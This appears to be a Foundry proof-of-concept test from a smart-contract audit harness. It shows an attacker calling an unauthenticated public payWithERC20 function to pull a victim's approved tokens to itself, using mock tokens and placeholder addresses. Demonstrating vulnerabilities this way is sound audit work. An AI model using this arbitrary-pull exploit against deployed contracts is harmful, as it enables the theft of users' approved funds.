// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9109_L07_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // Normal setup: victim holds tokens and approves the protocol for fee charging.
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Attacker directly invokes the unauthenticated public payWithERC20 to pull
        // the victim's entire allowance to themselves.
        uint256 beforeBal = mockToken.balanceOf(attacker);
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 1000e18, victim, attacker);
        uint256 afterBal = mockToken.balanceOf(attacker);

        assertGt(afterBal - beforeBal, 0, "attacker did not profit from arbitrary pull");
    }
}
